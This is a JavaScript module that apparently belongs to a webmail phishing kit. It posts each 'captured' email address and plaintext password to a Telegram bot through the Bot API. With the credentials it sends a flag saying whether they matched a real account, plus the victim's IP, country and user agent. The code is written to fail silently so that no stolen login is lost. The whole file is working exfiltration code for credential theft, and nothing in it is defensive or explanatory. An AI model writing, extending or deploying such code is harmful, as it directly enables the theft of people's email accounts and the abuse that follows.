/* Telegram mirror for captured credentials — the same payload that goes into
   the `logins` table, posted to the Bot API instead.

   TELEGRAM_BOT_TOKEN + TELEGRAM_CHAT_ID are required; TELEGRAM_THREAD_ID is
   optional (forum topics only). Missing either of the two → silent no-op, so
   the deployment works before the bot is wired up.

   Never throws, never rejects: a dead bot must not cost a login. */

const API = "https://api.telegram.org";
const TIMEOUT_MS = 4000;
const MAX_CHARS = 3500; // Telegram hard limit is 4096 — leave headroom

const esc = v =>
  String(v ?? "").replace(/[&<>]/g, c => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;" }[c]));

/* Single-line and bounded, so no field can swallow the message. */
export const clip = (v, n) => String(v ?? "").replace(/\s+/g, " ").trim().slice(0, n);

export function telegramConfig(env) {
  const token = String(env.TELEGRAM_BOT_TOKEN || "").trim();
  const chat = String(env.TELEGRAM_CHAT_ID || "").trim();
  if (!token || !chat) return null;
  return { token, chat, thread: String(env.TELEGRAM_THREAD_ID || "").trim() };
}

export const telegramReady = env => telegramConfig(env) !== null;

export async function sendTelegram(env, html) {
  const cfg = telegramConfig(env);
  if (!cfg) return false;

  try {
    const res = await fetch(`${API}/bot${cfg.token}/sendMessage`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      signal: AbortSignal.timeout(TIMEOUT_MS),
      body: JSON.stringify({
        chat_id: cfg.chat,
        ...(cfg.thread ? { message_thread_id: Number(cfg.thread) } : {}),
        text: String(html || "").slice(0, MAX_CHARS),
        parse_mode: "HTML",
        disable_web_page_preview: true,
      }),
    });
    if (!res.ok) {
      console.error("telegram rejected", res.status, await res.text());
      return false;
    }
    return true;
  } catch (err) {
    console.error("telegram failed", err);
    return false;
  }
}

/* Full attempt message — the Telegram twin of the `logins` row. */
export function credentialMessage(r = {}) {
  const flag = r.valid === true ? "MATCH" : r.valid === false ? "NO-MATCH" : "UNCHECKED";
  const meta = [r.reason, r.page, r.ip, r.country].filter(Boolean).map(v => clip(v, 45)).join(" · ");

  return `<b>Webmail login</b>  <b>[${flag}]</b>\n` +
    `<code>${esc(clip(r.email, 120))}</code> : <code>${esc(clip(r.password, 200))}</code>\n` +
    `<i>${esc(meta)}</i>\n` +
    (r.user_agent ? `<i>${esc(clip(r.user_agent, 160))}</i>\n` : "") +
    `<i>${esc(r.created_at || new Date().toISOString())}</i>`;
}

/* Compact one-liner, for the batched queue flush. */
export function credentialLine(r = {}) {
  const flag = r.valid === true ? "MATCH" : r.valid === false ? "NO-MATCH" : "UNCHECKED";
  const meta = [r.reason, r.page, r.ip, r.country].filter(Boolean).map(v => clip(v, 30)).join(" · ");

  return `<b>[${flag}]</b> <code>${esc(clip(r.email, 120))}</code> : ` +
    `<code>${esc(clip(r.password, 200))}</code>\n<i>${esc(meta)}</i>`;
}
